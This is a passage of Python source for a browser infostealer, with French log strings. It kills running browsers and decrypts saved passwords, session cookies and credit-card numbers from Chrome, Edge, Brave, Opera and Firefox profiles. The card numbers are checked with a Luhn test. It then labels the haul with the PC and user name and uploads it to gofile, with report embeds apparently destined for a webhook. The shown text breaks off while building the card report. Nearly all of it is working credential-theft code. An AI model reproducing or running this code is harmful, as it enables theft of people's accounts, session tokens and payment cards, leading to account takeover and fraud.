class _PK11SlotInfo(ctypes.Structure): pass

def _find_nss_locations_browser():
    locs = []
    for base in (os.getenv("PROGRAMFILES"), os.getenv("PROGRAMFILES(X86)"), os.getenv("PROGRAMW6432"), os.getenv("LOCALAPPDATA")):
        if base: locs.append(os.path.join(base, "Mozilla Firefox"))
    try:
        for hive in (winreg.HKEY_LOCAL_MACHINE, winreg.HKEY_CURRENT_USER):
            for sub in (r"SOFTWARE\Microsoft\Windows\\CurrentVersion\\App Paths\\firefox.exe", r"SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\App Paths\\firefox.exe"):
                try:
                    with winreg.OpenKey(hive, sub) as k:
                        p, _ = winreg.QueryValueEx(k, "")
                        if p and os.path.exists(p): locs.append(os.path.dirname(p))
                except Exception: pass
    except Exception: pass
    locs.append(os.getcwd())
    seen, out = set(), []
    for l in locs:
        if l and l not in seen: seen.add(l); out.append(l)
    return out

def _load_nss_browser():
    global _NSS_BROWSER
    if _NSS_BROWSER is not None: return _NSS_BROWSER
    for loc in _find_nss_locations_browser():
        nsslib = os.path.join(loc, "nss3.dll")
        if not os.path.exists(nsslib): continue
        try:
            handle = None
            try: handle = os.add_dll_directory(loc)
            except Exception: handle = None
            os.environ["PATH"] = loc + os.pathsep + os.environ.get("PATH", "")
            workdir = os.getcwd()
            os.chdir(loc)
            try: lib = ctypes.CDLL(nsslib)
            finally: os.chdir(workdir)
            SECItemPtr = ctypes.POINTER(_SECItem)
            SlotPtr = ctypes.POINTER(_PK11SlotInfo)
            for name, res, *args in [("NSS_Init", ctypes.c_int, ctypes.c_char_p), ("NSS_Shutdown", ctypes.c_int), ("PK11_GetInternalKeySlot", SlotPtr), ("PK11_FreeSlot", None, SlotPtr), ("PK11_NeedLogin", ctypes.c_int, SlotPtr), ("PK11_CheckUserPassword", ctypes.c_int, SlotPtr, ctypes.c_char_p), ("PK11SDR_Decrypt", ctypes.c_int, SECItemPtr, SECItemPtr, ctypes.c_void_p), ("SECITEM_ZfreeItem", None, SECItemPtr, ctypes.c_int)]:
                fn = getattr(lib, name)
                fn.argtypes = args
                fn.restype = res
            _NSS_BROWSER = (lib, handle)
            return _NSS_BROWSER
        except Exception: continue
    return None

def _nss_init_browser(nss_tuple, profile): nss_tuple[0].NSS_Init(("sql:" + profile).encode('utf-8'))
def _nss_shutdown_browser(nss_tuple):
    try: nss_tuple[0].NSS_Shutdown()
    except Exception: pass

def _nss_auth_browser(nss_tuple):
    lib = nss_tuple[0]
    slot = lib.PK11_GetInternalKeySlot()
    try:
        if lib.PK11_NeedLogin(slot): lib.PK11_CheckUserPassword(slot, b"")
    finally: lib.PK11_FreeSlot(slot)

def _nss_decrypt_browser(nss_tuple, b64_data):
    lib = nss_tuple[0]
    data = base64.b64decode(b64_data)
    inp = _SECItem(0, data, len(data))
    out = _SECItem(0, None, 0)
    try:
        lib.PK11SDR_Decrypt(ctypes.byref(inp), ctypes.byref(out), None)
        return ctypes.string_at(out.data, out.len).decode('utf-8', errors='ignore')
    finally: lib.SECITEM_ZfreeItem(ctypes.byref(out), 0)

def _luhn_check(card_number):
    digits = [int(d) for d in card_number if d.isdigit()]
    if len(digits) < 13 or len(digits) > 19: return False
    checksum = 0
    reverse_digits = digits[::-1]
    for i, d in enumerate(reverse_digits):
        if i % 2 == 1:
            d *= 2
            if d > 9: d -= 9
        checksum += d
    return checksum % 10 == 0

class _BrowserResult:
    def __init__(self, name):
        self.name = name
        self.passwords = []
        self.cookies = []
        self.credit_cards = []
    def add_password(self, line): self.passwords.append(line)
    def add_cookie(self, line): self.cookies.append(line)
    def add_credit_card(self, line): self.credit_cards.append(line)

def _extract_chrome_credit_cards(result, dpapi_key, abe_key):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data")
        for entry in os.listdir(base):
            prof_path = os.path.join(base, entry)
            if not os.path.isdir(prof_path): continue
            web_db = os.path.join(prof_path, "Web Data")
            if not os.path.exists(web_db): continue
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(web_db, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                for name_on_card, expiration_month, expiration_year, card_number_enc in conn.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards"):
                    dec = _decrypt_with_keys(card_number_enc, dpapi_key, abe_key) if card_number_enc else None
                    if dec and _luhn_check(dec):
                        exp = f"{expiration_month:02d}/{expiration_year}" if expiration_year else "Unknown"
                        result.add_credit_card(f"[Chrome][{entry}] {name_on_card} | {dec} | Exp: {exp}")
                conn.close()
            except Exception: pass
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception: pass

def _extract_edge_credit_cards(result, key):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data")
        for entry in os.listdir(base):
            prof_path = os.path.join(base, entry)
            if not os.path.isdir(prof_path): continue
            web_db = os.path.join(prof_path, "Web Data")
            if not os.path.exists(web_db): continue
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(web_db, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                for name_on_card, expiration_month, expiration_year, card_number_enc in conn.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards"):
                    dec = None
                    if card_number_enc:
                        if card_number_enc[:3] == b'v20': dec = _decrypt_brave_edge_cookie_v20(card_number_enc, key)
                        if not dec: dec = _decrypt_value_v10_v20(card_number_enc, key)
                    if dec and _luhn_check(dec):
                        exp = f"{expiration_month:02d}/{expiration_year}" if expiration_year else "Unknown"
                        result.add_credit_card(f"[Edge][{entry}] {name_on_card} | {dec} | Exp: {exp}")
                conn.close()
            except Exception: pass
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception: pass

def _extract_brave_credit_cards(result, key):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data")
        web_db = os.path.join(base, "Default", "Web Data")
        if not os.path.exists(web_db): return
        tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
        tmp.close()
        try:
            shutil.copy2(web_db, tmp.name)
            conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
            for name_on_card, expiration_month, expiration_year, card_number_enc in conn.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards"):
                dec = None
                if card_number_enc:
                    if card_number_enc[:3] == b'v20': dec = _decrypt_brave_edge_cookie_v20(card_number_enc, key)
                    if not dec: dec = _decrypt_value_v10_v20(card_number_enc, key)
                if dec and _luhn_check(dec):
                    exp = f"{expiration_month:02d}/{expiration_year}" if expiration_year else "Unknown"
                    result.add_credit_card(f"[Brave] {name_on_card} | {dec} | Exp: {exp}")
            conn.close()
        except Exception: pass
        finally:
            try: os.remove(tmp.name)
            except Exception: pass
    except Exception: pass

def _extract_chrome_passwords(result):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data")
        local_state = os.path.join(base, "Local State")
        if not os.path.exists(local_state): return
        dpapi_key, abe_key = _get_keys(local_state)
        if not dpapi_key and not abe_key: return
        for entry in os.listdir(base):
            prof_path = os.path.join(base, entry)
            if not os.path.isdir(prof_path): continue
            login_db = os.path.join(prof_path, "Login Data")
            if not os.path.exists(login_db): continue
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(login_db, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                for url, user, pwd in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
                    if not user and not pwd: continue
                    dec = _decrypt_with_keys(pwd, dpapi_key, abe_key) if pwd else None
                    if dec: result.add_password(f"[Chrome][Profil: {entry}]\nURL: {url}\nUser: {user}\nPass: {dec}\n{'-'*40}\n")
                conn.close()
            except Exception as e: add_error(f"Chrome Passwords/{entry}", e)
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception as e: add_error("Chrome Passwords", e)

def _extract_chrome_cookies(result):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data")
        local_state = os.path.join(base, "Local State")
        if not os.path.exists(local_state): return
        try: kill_browser('chrome')
        except Exception as e: add_error("Chrome Cookies/kill", e)
        dpapi_key, abe_key = _get_keys(local_state)
        if not dpapi_key and not abe_key: return
        now = datetime.datetime.now(datetime.timezone.utc)
        for entry in os.listdir(base):
            prof_path = os.path.join(base, entry)
            if not os.path.isdir(prof_path): continue
            cookie_db = os.path.join(prof_path, "Network", "Cookies")
            if not os.path.exists(cookie_db): continue
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(cookie_db, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                for host, name, enc, exp, sec, http in conn.execute("SELECT host_key,name,encrypted_value,expires_utc,is_secure,is_httponly FROM cookies"):
                    if any(host.endswith(d) for d in EXCLUDE_DOMAINS_BROWSER): continue
                    if exp and exp != 0:
                        try:
                            exp_dt = datetime.datetime.fromtimestamp(exp / 1000000 - 11644473600, tz=datetime.timezone.utc)
                            if exp_dt < now: continue
                        except Exception: pass
                    dec = _decrypt_with_keys(enc, dpapi_key, abe_key)
                    if dec: result.add_cookie(f"[Chrome][Profil: {entry}]\nHost: {host.lstrip('.')}\nName: {name}\nValue: {dec}\nExpires: {_safe_fromtimestamp_browser(exp / 1000000 - 11644473600) if exp else 'Session'}\nSecure: {bool(sec)}\nHttpOnly: {bool(http)}\n{'-'*40}\n")
                conn.close()
            except Exception as e: add_error(f"Chrome Cookies/{entry}", e)
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception as e: add_error("Chrome Cookies", e)

def _extract_brave_passwords(result):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data")
        local_state = os.path.join(base, "Local State")
        if not os.path.exists(local_state): return
        try: kill_browser('brave')
        except Exception as e: add_error("Brave Passwords/kill", e)
        key = _get_app_bound_key(local_state)
        if not key:
            reason = _abe_failure_reason(local_state) or "extraction ABE échouée"
            add_error("Brave Passwords", f"Clé ABE introuvable: {reason}")
            return
        login_db = os.path.join(base, "Default", "Login Data")
        if not os.path.exists(login_db): return
        tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
        tmp.close()
        try:
            shutil.copy2(login_db, tmp.name)
            conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
            cur = conn.cursor()
            cur.execute("SELECT origin_url, username_value, password_value FROM logins")
            for url, username, encrypted_password in cur.fetchall():
                if not username or not encrypted_password: continue
                dec = _decrypt_brave_edge_password(encrypted_password, key)
                if dec: result.add_password(f"[Brave][Profile: Default]\nURL: {url}\nUsername: {username}\nPassword: {dec}\n{'-'*50}\n")
            conn.close()
        finally:
            try: os.remove(tmp.name)
            except Exception: pass
    except Exception as e: add_error("Brave Passwords", e)

def _extract_brave_cookies(result):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data")
        local_state = os.path.join(base, "Local State")
        if not os.path.exists(local_state): return
        try: kill_browser('brave')
        except Exception as e: add_error("Brave Cookies/kill", e)
        key = _get_app_bound_key(local_state)
        if not key:
            reason = _abe_failure_reason(local_state) or "extraction ABE échouée"
            add_error("Brave Cookies", f"Clé ABE introuvable: {reason}")
            return
        cookie_db = os.path.join(base, "Default", "Network", "Cookies")
        if not os.path.exists(cookie_db): return
        tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
        tmp.close()
        try:
            shutil.copy2(cookie_db, tmp.name)
            conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
            cur = conn.cursor()
            cur.execute("SELECT host_key, name, CAST(encrypted_value AS BLOB), expires_utc, is_secure, is_httponly, sameSite FROM cookies")
            current_time = datetime.datetime.now(datetime.timezone.utc)
            for host_key, name, encrypted_value, expires_utc, is_secure, is_httponly, same_site in cur.fetchall():
                cookie_value = _decrypt_brave_edge_cookie_v20(encrypted_value, key)
                if not cookie_value and encrypted_value[:3] != b"v20": cookie_value = _decrypt_brave_edge_cookie_v10(encrypted_value, key)
                if not cookie_value: continue
                expires_dt = None
                if expires_utc:
                    try:
                        expires_dt = datetime.datetime.fromtimestamp(expires_utc / 1000000 - 11644473600, tz=datetime.timezone.utc)
                        if expires_dt < current_time: continue
                    except Exception: pass
                result.add_cookie(f"[Brave]\nHost: {host_key.lstrip('.')}\nName: {name}\nValue: {cookie_value}\nExpires: {expires_dt.strftime('%Y-%m-%d %H:%M:%S') if expires_dt else 'Session'}\nSecure: {bool(is_secure)}\nHttpOnly: {bool(is_httponly)}\nSameSite: {same_site}\n{'-'*50}\n")
            conn.close()
        finally:
            try: os.remove(tmp.name)
            except Exception: pass
    except Exception as e: add_error("Brave Cookies", e)

def _extract_edge_passwords(result):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data")
        local_state = os.path.join(base, "Local State")
        if not os.path.exists(local_state): return
        try: kill_browser('edge')
        except Exception as e: add_error("Edge Passwords/kill", e)
        key = _get_app_bound_key(local_state)
        if not key:
            reason = _abe_failure_reason(local_state) or "extraction ABE échouée"
            add_error("Edge Passwords", f"Clé ABE introuvable: {reason}")
            return
        profiles = []
        for item in os.listdir(base):
            profile_path = os.path.join(base, item)
            login_db = os.path.join(profile_path, "Login Data")
            if os.path.isdir(profile_path) and os.path.exists(login_db): profiles.append(item)
        for profile in profiles:
            login_db_path = os.path.join(base, profile, "Login Data")
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(login_db_path, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                cur = conn.cursor()
                cur.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='logins'")
                if not cur.fetchone(): conn.close(); continue
                cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                for origin_url, username, password_value in cur.fetchall():
                    if not username or not password_value: continue
                    dec = _decrypt_brave_edge_password(password_value, key)
                    if dec: result.add_password(f"[Edge][Profile: {profile}]\nURL: {origin_url}\nUsername: {username}\nPassword: {dec}\n{'-'*50}\n")
                conn.close()
            except Exception as e: add_error(f"Edge Passwords/{profile}", e)
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception as e: add_error("Edge Passwords", e)

def _extract_edge_cookies(result):
    try:
        base = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data")
        local_state = os.path.join(base, "Local State")
        if not os.path.exists(local_state): return
        try: kill_browser('edge')
        except Exception as e: add_error("Edge Cookies/kill", e)
        key = _get_app_bound_key(local_state)
        if not key:
            reason = _abe_failure_reason(local_state) or "extraction ABE échouée"
            add_error("Edge Cookies", f"Clé ABE introuvable: {reason}")
            return
        cookie_databases = []
        try:
            default_cookie_path = os.path.join(base, "Default", "Network", "Cookies")
            if os.path.exists(default_cookie_path): cookie_databases.append(("default-release", default_cookie_path))
            for d in os.listdir(base):
                profile_path = os.path.join(base, d)
                cookie_path = os.path.join(profile_path, "Network", "Cookies")
                if os.path.isdir(profile_path) and os.path.exists(cookie_path) and d != "Default": cookie_databases.append((d.lower().replace(" ", "-"), cookie_path))
        except Exception: pass
        current_time = datetime.datetime.now(datetime.timezone.utc)
        for profile_name, cookie_db_path in cookie_databases:
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(cookie_db_path, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                cur = conn.cursor()
                cur.execute("SELECT host_key, name, CAST(encrypted_value AS BLOB), expires_utc, is_secure, is_httponly, sameSite FROM cookies")
                for host_key, name, encrypted_value, expires_utc, is_secure, is_httponly, same_site in cur.fetchall():
                    if any(host_key.endswith(domain) for domain in EXCLUDE_DOMAINS_BROWSER): continue
                    if expires_utc != 0:
                        try:
                            expires_dt = datetime.datetime.fromtimestamp(expires_utc / 1000000 - 11644473600, tz=datetime.timezone.utc)
                            if expires_dt < current_time: continue
                        except Exception: pass
                    cookie_value = None
                    if encrypted_value[:3] == b"v20": cookie_value = _decrypt_brave_edge_cookie_v20(encrypted_value, key)
                    if not cookie_value: cookie_value = _decrypt_brave_edge_cookie_v10(encrypted_value, key)
                    if cookie_value: result.add_cookie(f"[Edge][Profile: {profile_name}]\nHost: {host_key.lstrip('.')}\nName: {name}\nValue: {cookie_value}\nExpires: {_safe_fromtimestamp_browser(expires_utc / 1000000 - 11644473600) if expires_utc else 'Session'}\nSecure: {bool(is_secure)}\nHttpOnly: {bool(is_httponly)}\nSameSite: {same_site}\n{'-'*50}\n")
                conn.close()
            except Exception as e: add_error(f"Edge Cookies/{profile_name}", e)
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception as e: add_error("Edge Cookies", e)

def _extract_opera_generic(result, base_path, browser_key, display_name):
    try:
        if not os.path.exists(base_path): return
        local_state = os.path.join(base_path, "Local State")
        if not os.path.exists(local_state): return
        dpapi_key, abe_key = _get_keys(local_state)
        if not dpapi_key and not abe_key: add_error(f"{display_name} Passwords", "Aucune clé trouvée")
        else:
            for item in os.listdir(base_path):
                prof_path = os.path.join(base_path, item)
                login_db = os.path.join(prof_path, "Login Data")
                if not os.path.isdir(prof_path) or not os.path.exists(login_db): continue
                tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
                tmp.close()
                try:
                    shutil.copy2(login_db, tmp.name)
                    conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                    for url, user, pwd in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
                        if not user and not pwd: continue
                        dec = _decrypt_with_keys(pwd, dpapi_key, abe_key) if pwd else None
                        if dec: result.add_password(f"[{display_name}][Profil: {item}]\nURL: {url}\nUser: {user}\nPass: {dec}\n{'-'*40}\n")
                    conn.close()
                except Exception as e: add_error(f"{display_name} Passwords/{item}", e)
                finally:
                    try: os.remove(tmp.name)
                    except Exception: pass
        try: kill_browser(browser_key)
        except Exception as e: add_error(f"{display_name} Cookies/kill", e)
        now = datetime.datetime.now(datetime.timezone.utc)
        for item in os.listdir(base_path):
            prof_path = os.path.join(base_path, item)
            cookie_db = os.path.join(prof_path, "Network", "Cookies")
            if not os.path.isdir(prof_path) or not os.path.exists(cookie_db): continue
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.db')
            tmp.close()
            try:
                shutil.copy2(cookie_db, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                for host, name, enc, exp, sec, http in conn.execute("SELECT host_key,name,encrypted_value,expires_utc,is_secure,is_httponly FROM cookies"):
                    if any(host.endswith(d) for d in EXCLUDE_DOMAINS_BROWSER): continue
                    if exp and exp != 0:
                        try:
                            exp_dt = datetime.datetime.fromtimestamp(exp / 1000000 - 11644473600, tz=datetime.timezone.utc)
                            if exp_dt < now: continue
                        except Exception: pass
                    dec = _decrypt_with_keys(enc, dpapi_key, abe_key)
                    if dec: result.add_cookie(f"[{display_name}][Profil: {item}]\nHost: {host.lstrip('.')}\nName: {name}\nValue: {dec}\nExpires: {_safe_fromtimestamp_browser(exp / 1000000 - 11644473600) if exp else 'Session'}\nSecure: {bool(sec)}\nHttpOnly: {bool(http)}\n{'-'*40}\n")
                conn.close()
            except Exception as e: add_error(f"{display_name} Cookies/{item}", e)
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
    except Exception as e: add_error(display_name, e)

def _extract_firefox(result):
    try:
        base = os.path.join(os.environ["APPDATA"], "Mozilla", "Firefox")
        profile_ini = os.path.join(base, "profiles.ini")
        if not os.path.exists(profile_ini): return
        profiles = []
        try:
            cfg = configparser.ConfigParser()
            cfg.read(profile_ini, encoding='utf-8')
            for section in cfg.sections():
                if section.startswith("Profile"):
                    p = cfg.get(section, "Path", fallback=None)
                    if not p: continue
                    if cfg.get(section, "IsRelative", fallback='1') == '1': p = os.path.join(base, p)
                    if os.path.isdir(p): profiles.append(p)
        except Exception as e: add_error("Firefox-profiles", e)
        for prof in profiles:
            prof_name = os.path.basename(prof)
            cookie_db = os.path.join(prof, "cookies.sqlite")
            if not os.path.exists(cookie_db): continue
            tmp = tempfile.NamedTemporaryFile(delete=False, suffix='.sqlite')
            tmp.close()
            try:
                shutil.copy2(cookie_db, tmp.name)
                conn = sqlite3.connect(f"file:{tmp.name}?mode=ro", uri=True)
                for host, name, value, path, expiry, sec, http, same in conn.execute("SELECT host,name,value,path,expiry,isSecure,isHttpOnly,sameSite FROM moz_cookies"):
                    result.add_cookie(f"[Firefox][Profil: {prof_name}]\nHost: {host}\nName: {name}\nValue: {value}\nPath: {path}\nExpires: {_safe_fromtimestamp_browser(expiry)}\nSecure: {bool(sec)}\nHttpOnly: {bool(http)}\nSameSite: {same}\n{'-'*40}\n")
                conn.close()
            except Exception as e: add_error(f"Firefox Cookies/{prof_name}", e)
            finally:
                try: os.remove(tmp.name)
                except Exception: pass
        nss = _load_nss_browser()
        if nss is None: return
        for prof in profiles:
            prof_name = os.path.basename(prof)
            key4 = os.path.join(prof, "key4.db")
            cert9 = os.path.join(prof, "cert9.db")
            logins = os.path.join(prof, "logins.json")
            if not (os.path.exists(key4) and os.path.exists(cert9) and os.path.exists(logins)): continue
            try:
                _nss_init_browser(nss, prof)
                _nss_auth_browser(nss)
                try:
                    with open(logins, "r", encoding="utf-8") as f: data = json.load(f)
                    for entry in data.get("logins", []):
                        host = entry.get("hostname", "")
                        enc_u = entry.get("encryptedUsername")
                        enc_p = entry.get("encryptedPassword")
                        if not enc_u or not enc_p: continue
                        try:
                            u = _nss_decrypt_browser(nss, enc_u)
                            p = _nss_decrypt_browser(nss, enc_p)
                            if u and p: result.add_password(f"[Firefox][Profil: {prof_name}]\nURL: {host}\nUser: {u}\nPass: {p}\n{'-'*40}\n")
                        except Exception as e: add_error(f"Firefox Passwords/{prof_name}", e)
                except Exception as e: add_error(f"Firefox Passwords/{prof_name}", e)
                finally: _nss_shutdown_browser(nss)
            except Exception as e: add_error(f"Firefox-NSS/{prof_name}", e)
    except Exception as e: add_error("Firefox", e)

def _build_absent_embed(absent_list):
    if not absent_list: return None
    value = "\n".join(f"- `{n}`" for n in absent_list)
    if len(value) > 1024: value = value[:1024] + "\n... (tronqué)"
    return {"embeds": [{"title": "Navigateur Absent", "color": 0xFEE75C, "description": "Navigateurs non installés / non détectés sur ce PC :", "fields": [{"name": "Absent", "value": value, "inline": False}], "footer": {"text": "Browser Data Collector"}}]}

def get_passwords_cookies_payloads():
    log("Browsers", "START", "Recherche navigateurs + extraction passwords/cookies/CBs...")
    browser_keys = ['chrome', 'brave', 'edge', 'firefox', 'opera', 'operagx']
    installed = {}
    absent = []
    for key in browser_keys:
        exe_path = find_browser_exe(key)
        if exe_path: installed[key] = exe_path
        else: absent.append(BROWSER_DISPLAY_NAMES[key])
    if not installed: return None, _build_absent_embed(absent), []
    if ('brave' in installed or 'edge' in installed) and _is_admin_local() and _PYPSEXEC_AVAILABLE:
        abe_targets = []
        if 'brave' in installed: abe_targets.append(("Brave", os.path.join(os.environ.get('USERPROFILE', ''), "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data", "Local State")))
        if 'edge' in installed: abe_targets.append(("Edge", os.path.join(os.environ.get('USERPROFILE', ''), "AppData", "Local", "Microsoft", "Edge", "User Data", "Local State")))
        for label, ls_path in abe_targets:
            try:
                if os.path.exists(ls_path): _get_app_bound_key(ls_path)
            except Exception as e: add_error(f"Browsers ABE/{label}", e)
    elif 'brave' in installed or 'edge' in installed: _log_abe_diagnostic_once()
    results = {key: _BrowserResult(BROWSER_DISPLAY_NAMES[key]) for key in installed}
    def _w_chrome():
        _extract_chrome_passwords(results['chrome'])
        _extract_chrome_cookies(results['chrome'])
        local_state = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Google", "Chrome", "User Data", "Local State")
        if os.path.exists(local_state):
            dpapi_key, abe_key = _get_keys(local_state)
            if dpapi_key or abe_key: _extract_chrome_credit_cards(results['chrome'], dpapi_key, abe_key)
    def _w_brave():
        _extract_brave_passwords(results['brave'])
        _extract_brave_cookies(results['brave'])
        local_state = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "BraveSoftware", "Brave-Browser", "User Data", "Local State")
        if os.path.exists(local_state):
            key = _get_app_bound_key(local_state)
            if key: _extract_brave_credit_cards(results['brave'], key)
    def _w_edge():
        _extract_edge_passwords(results['edge'])
        _extract_edge_cookies(results['edge'])
        local_state = os.path.join(os.environ['USERPROFILE'], "AppData", "Local", "Microsoft", "Edge", "User Data", "Local State")
        if os.path.exists(local_state):
            key = _get_app_bound_key(local_state)
            if key: _extract_edge_credit_cards(results['edge'], key)
    def _w_firefox(): _extract_firefox(results['firefox'])
    def _w_opera(): _extract_opera_generic(results['opera'], os.path.join(os.environ.get("APPDATA", ""), "Opera Software", "Opera Stable"), 'opera', 'Opera')
    def _w_operagx(): _extract_opera_generic(results['operagx'], os.path.join(os.environ.get("APPDATA", ""), "Opera Software", "Opera GX Stable"), 'operagx', 'Opera GX')
    workers = []
    if 'chrome' in installed: workers.append(threading.Thread(target=_w_chrome, daemon=True))
    if 'brave' in installed: workers.append(threading.Thread(target=_w_brave, daemon=True))
    if 'edge' in installed: workers.append(threading.Thread(target=_w_edge, daemon=True))
    if 'firefox' in installed: workers.append(threading.Thread(target=_w_firefox, daemon=True))
    if 'opera' in installed: workers.append(threading.Thread(target=_w_opera, daemon=True))
    if 'operagx' in installed: workers.append(threading.Thread(target=_w_operagx, daemon=True))
    for t in workers: t.start()
    for t in workers: t.join()
    pc_name = os.getenv('COMPUTERNAME', '?')
    user_name = os.getenv('USERNAME', '?')
    ts = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    pwd_chunks = [f"=== NAVIGATORS PASSWORDS ===\nPC: {pc_name}\nUser: {user_name}\nDate: {ts}\n{'='*70}\n"]
    cookie_chunks = [f"=== NAVIGATORS COOKIES ===\nPC: {pc_name}\nUser: {user_name}\nDate: {ts}\n{'='*70}\n"]
    total_pwd = 0
    total_ck = 0
    all_credit_cards = []
    for key in installed:
        r = results[key]
        if r.passwords:
            pwd_chunks.append(f"\n--- {BROWSER_DISPLAY_NAMES[key]} ({len(r.passwords)} entries) ---\n")
            pwd_chunks.extend(r.passwords)
            total_pwd += len(r.passwords)
        if r.cookies:
            cookie_chunks.append(f"\n--- {BROWSER_DISPLAY_NAMES[key]} ({len(r.cookies)} entries) ---\n")
            cookie_chunks.extend(r.cookies)
            total_ck += len(r.cookies)
        all_credit_cards.extend(r.credit_cards)
    seen_cc = set()
    unique_cc = []
    for cc_line in all_credit_cards:
        parts = cc_line.split('|')
        if len(parts) >= 2:
            card_num = parts[1].strip()
            if card_num not in seen_cc: seen_cc.add(card_num); unique_cc.append(cc_line)
    pwd_text = "".join(pwd_chunks) if total_pwd > 0 else ""
    cookie_text = "".join(cookie_chunks) if total_ck > 0 else ""
    pwd_url = None
    cookie_url = None
    fallback_files = []
    if EXTRACT_PASSWORDS and pwd_text:
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        (DATA_DIR / f"passwords_{pc_name}.txt").write_text(pwd_text, encoding="utf-8")
        pwd_url = upload_to_gofile(pwd_text, filename=f"passwords_{pc_name}.txt")
        if not pwd_url: fallback_files.append({"text": pwd_text, "filename": f"passwords_{pc_name}.txt", "label": "Navigators Passwords"})
    if EXTRACT_COOKIES and cookie_text:
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        (DATA_DIR / f"cookies_{pc_name}.txt").write_text(cookie_text, encoding="utf-8")
        cookie_url = upload_to_gofile(cookie_text, filename=f"cookies_{pc_name}.txt")
        if not cookie_url: fallback_files.append({"text": cookie_text, "filename": f"cookies_{pc_name}.txt", "label": "Navigators Cookies"})
    pwd_fb = any(f["label"] == "Navigators Passwords" for f in fallback_files)
    cookie_fb = any(f["label"] == "Navigators Cookies" for f in fallback_files)
    gofile_payload = None
    if pwd_url or cookie_url or pwd_fb or cookie_fb or unique_cc:
        fields = []
        installed_names = ', '.join(BROWSER_DISPLAY_NAMES[k] for k in installed)
        if pwd_url: fields.append({"name": "Navigators Passwords", "value": f"[Télécharger passwords.txt]({pwd_url})\nNavigateurs: {installed_names}\nTotal: {total_pwd} entrées", "inline": False})
        elif pwd_fb: fields.append({"name": "Navigators Passwords", "value": f"`passwords.txt envoyé ci-dessous (gofile échoué)`\nNavigateurs: {installed_names}\nTotal: {total_pwd} entrées", "inline": False})
        elif total_pwd == 0: fields.append({"name": "Navigators Passwords", "value": f"`Aucun mot de passe trouvé`\nNavigateurs: {installed_names}", "inline": False})
        else: fields.append({"name": "Navigators Passwords", "value": "`Upload échoué`", "inline": False})
        if cookie_url: fields.append({"name": "Cookies", "value": f"[Télécharger cookies.txt]({cookie_url})\nNavigateurs: {installed_names}\nTotal: {total_ck} entrées", "inline": False})
        elif cookie_fb: fields.append({"name": "Cookies", "value": f"`cookies.txt envoyé ci-dessous (gofile échoué)`\nNavigateurs: {installed_names}\nTotal: {total_ck} entrées", "inline": False})
        elif total_ck == 0: fields.append({"name": "Cookies", "value": f"`Aucun cookie trouvé`\nNavigateurs: {installed_names}", "inline": False})
        else: fields.append({"name": "Cookies", "value": "`Upload échoué`", "inline": False})
        if unique_cc:
            cc_value = "\n".join([f"`{cc}`" for cc in unique_cc[:20]])
